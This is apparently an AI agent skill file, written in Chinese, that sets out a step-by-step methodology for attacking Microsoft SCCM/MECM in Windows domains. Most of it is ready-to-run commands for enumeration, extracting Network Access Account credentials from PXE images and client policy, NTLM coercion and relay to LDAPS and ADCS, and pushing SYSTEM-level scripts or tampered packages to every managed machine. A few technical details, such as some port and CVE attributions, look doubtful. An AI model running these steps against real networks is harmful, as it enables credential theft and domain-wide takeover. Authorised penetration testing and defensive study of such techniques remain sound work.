---
disable-model-invocation: true
name: sccm-attack
description: "Microsoft SCCM/MECM (Configuration Manager) 攻击方法论。当域环境中发现 SCCM 站点服务器、SMS_SITE 共享、SMS Provider、ccmexec、PXE 分发点，或 LDAP 中存在 System Management 容器时使用。覆盖站点与边界枚举、NAA 凭据提取、PXE 启动镜像劫持、SMB 强制认证 + NTLM 中继、客户端推送提权、SMS Provider 权限滥用、任务序列与应用程序部署滥用，是内网获取 SYSTEM 与域管的高价值路径"
metadata:
  tags: "sccm,mecm,configuration-manager,sms-provider,sms-admin,naa,network-access-account,pxe,ccmexec,dp,distribution-point,site-server,task-sequence,ntlm-relay,内网,域渗透,提权"
  category: "lateral"
---

# SCCM / MECM 攻击

SCCM 在域内几乎必开，且天然拥有：
- 对全部客户端的 **SYSTEM 级执行权**（客户端以 SYSTEM 运行任务序列）
- **NAA** 与 **客户端推送账户** 的明文/可解凭据
- 对站点数据库的**高权限**（SMS Provider）

一句话：**SCCM 站点管理员 ≈ 全域控制**。拿不到域管时，先确认有没有 SCCM。

## Phase 0 — 确认存在与边界

### 权限内枚举（普通域用户即可）

```bash
# 1. 查 LDAP 中的 System Management 容器
ldapsearch -x -H ldap://dc.corp.local -D 'user@corp.local' -w 'pass' \
  -b "CN=System Management,CN=System,DC=corp,DC=local"

# 2. 查 mSSMSManagementPoint 服务连接点（SCP）
ldapsearch -x -H ldap://dc.corp.local -b "DC=corp,DC=local" \
  "(objectClass=mSSMSManagementPoint)" mSSMSMPName dNSHostName
```

```powershell
# Windows 上直接查（无需额外工具）
([ADSISearcher]"(objectClass=mSSMSManagementPoint)").FindAll() | % { $_.Properties }
Get-ADObject -Filter 'ObjectClass -eq "mSSMSManagementPoint"' -Properties *
```

### 网络侧指纹

| 目标 | 特征 |
|---|---|
| 445 | 共享 `SMS_<SITECODE>`（站点服务器）、`SCCMContentLib$`、`SMSPKGD$` |
| 80/443 | `/SMS_MP/`、`/.sms_aut?mplist`、`/ccm_system/`、`/NMTS/` |
| 8530/8531 | 默认软件更新点 WSUS |
| 4789/1080 | PXE 分发点（需 WDS）、SMS 站点通信 |
| 27001-27003 | 站点服务器通信端口 |

```bash
nmap -p445,80,443,8530,8531,27001,27002,27003 --script smb-enum-shares -Pn 10.0.0.0/24
crackmapexec smb 10.0.0.10 -u user -p pass --shares | grep -i sms
```

判据：出现 `SMS_SITE` 或 `SMS_MP` 即确认，记下 **site code**（共享名 `SMS_<三位码>`）。

## Phase 1 — 工具化枚举（sccmhunter / SharpSCCM）

```bash
# 远程枚举（推荐起点）
python3 sccmhunter.py find -u user -p 'pass' -d corp.local -dc-ip 10.0.0.1

# 枚举站点系统角色、管理点、分发点
python3 sccmhunter.py http -u user -p 'pass' -d corp.local -dc-ip 10.0.0.1
python3 sccmhunter.py show -all
```

```powershell
# SharpSCCM（内存执行，隐蔽性好）
SharpSCCM.exe local class -sms 10.0.0.10 -sitecode S01
SharpSCCM.exe get sites
SharpSCCM.exe get devices -sms 10.0.0.10 -sitecode S01
SharpSCCM.exe get users  -sms 10.0.0.10 -sitecode S01
```

判据：能列出站点/设备/用户 = 有 SMS Provider 读权限，继续 Phase 2。

## Phase 2 — NAA（Network Access Account）凭据提取

NAA 是客户端在无域登录时访问内容用的**域账号**，明文加密后随客户端策略下发，**任何能读客户端策略的机器都能解密**。

三条取法：

### 2.1 从 PXE 启动镜像（最稳，无需管理员）
PXE 引导的 WinPE 镜像里有 `<TSVariables>` 配置，含 NAA。工具 `PXEThief`：
```bash
python3 pxethief.py 2 <site-server-ip> <sitecode>          # 探测 PXE 文件
python3 pxethief.py 4 <site-server-ip> <sitecode>          # 解出含 NAA 的变量
python3 pxethief.py 5 <variable-file>                      # 解密 NAA
```
手工路径：SMB 访问分发点共享 `SMSBoot` / `SMSPKG`，下载 `.wim`，`wimlib-imagex extract`，检索 `NetworkAccessUsername`。

### 2.2 从客户端本地策略（有主机权限时）
```powershell
# 客户端会把策略存本地，含 NAA（DPAPI 保护）
Get-ChildItem "C:\Windows\CCM\Policy\Machine\ActualConfig" -Recurse |
  Select-String -Pattern "NetworkAccessUsername|NetworkAccessPassword"
```
解密：客户端以 SYSTEM 运行，用 `mimikatz # dpapi::blob` 或 `SharpDPAPI` 以 SYSTEM 解。

### 2.3 从 SMS Provider WMI
```powershell
Get-WmiObject -Namespace "root\ccm\policy\machine\actualconfig" -Class "CCM_NetworkAccessAccount"
```
判据：得到 `NetworkAccessUsername` + `NetworkAccessPassword` → 尝试该账号在内网其他系统的复用（常用于文件服务器、数据库）。

## Phase 3 — SMB 强制认证 + NTLM 中继（无凭据也能打）

SCCM 客户端**用机器账号**访问站点服务器/分发点的 SMB 共享。若站点服务器未强制 SMB 签名：

1. 用 Responder 或强制认证（printerbug / PetitPotam / DFSCoerce）触发目标机器向攻击者发起 NTLM 认证
2. `ntlmrelayx` 中继到 **LDAP(S)** 或 **ADCS**：
```bash
impacket-ntlmrelayx -t ldaps://dc.corp.local --escalate-user attacker --delegate-access
impacket-ntlmrelayx -t http://adcs.corp.local/certsrv/certfnsh.asp --adcs --template Machine
```
3. 中继到 ADCS 拿机器证书 → RBCD / S4U 拿机器权限

判据：`ntlmrelayx` 输出 `Authenticating connection from CORP\SCCM_SERVER$` 且中继成功。

>SCCM 场景的高频中继点：管理点的 `/ccm_system_windowsauth/request`、客户端定位服务、站点服务器共享。由于 SCCM 服务器通常是「高价值 + 签名为非强制」，这条链在实战中命中率很高。

## Phase 4 — SMS Provider 与站点服务器提权

### 4.1 SMS Provider 权限分级
SCCM 的权限由三个角色决定：**Full Administrator / Operations Administrator / Read-only Analyst**。检查当前账号是否有：
```powershell
# 查当前账号在 SCCM 中的角色
Get-CMAdministrativeUser -Name "CORP\attacker"
# 查所有管理员
SharpSCCM.exe get admins -sms 10.0.0.10 -sitecode S01
```

### 4.2 从 SMS Admin 到 SYSTEM / 域管
有 **Full Administrator** 后，最短路径是**部署一个以 SYSTEM 运行的应用/脚本到目标主机**：
```powershell
# 用 SCCM 部署脚本到所有设备（立即执行）
New-CMScript -ScriptName "x" -ScriptText "cmd /c whoami > C:\pwn.txt"
# 或部署应用/包到集合
```
更快的自动化路径：`SharpSCCM.exe invoke client -d <device> -m <module>`
判据：目标主机上命令以 SYSTEM 执行。

### 4.3 客户端推送账户（Client Push）滥用
客户端推送使用 `ccmsetup` 以**站点服务器机器账号**或配置的推送账户连接目标。若能控制一台机器并让站点服务器向它推送：
- 目标机器上开 SMB 监听，捕获推送账户的 NTLM → 中继/破解
- 或利用 `ccmsetup.exe` 的 `/source:` 参数让客户端从攻击者控制的分发点取包（若允许）

## Phase 5 — 任务序列与内容滥用

| 攻击 | 条件 | 效果 |
|---|---|---|
| 改任务序列中的脚本/命令 | 对包有写权限 | 在所有部署该序列的机器上 SYSTEM 执行 |
| 替换分发包内容 | 对 `SMSPKGD$`/内容库有写权限 | 供应链式批量执行 |
| PXE 响应劫持 | 能中间人 PXE 网络 | 下发恶意 boot image / 修改启动变量 |
| 客户端策略篡改 | 控制本地策略目录 | 让客户端从恶意 MP/DP 拉配置 |

判据：任务序列部署后目标机执行攻击者命令。

## 关键证据与记录

每次验证记录：站点码、站点服务器、管理点、使用的账号与权限级别、NAA 是否解出、中继来源机器、执行的命令与回显。SCCM 的洞通常是**配置类**（权限过大、签名不强制、NAA 复用），报告要写清「谁能做什么、影响多少台」。

## 失败转向

- 无 SMS Provider 权限 → 转 Phase 3 中继，不需要凭据
- 站点服务器强制 SMB 签名 → 转 ADCS 中继（`--adcs`），或查 SCCM 自身 CVE（如 CVE-2021-38647 Open Management Infrastructure，查 kb-cloud-container）
- 完全无 SCCM → 回 `ad-domain-attack` 找其他路径（ADCS、委派、ACL）

## 参考工具速查

```bash
# 安装
pip install sccmhunter
# SharpSCCM: https://github.com/Mayyhem/SharpSCCM
# PXEThief:  https://github.com/MWR-CyberSec/PXEThief
```
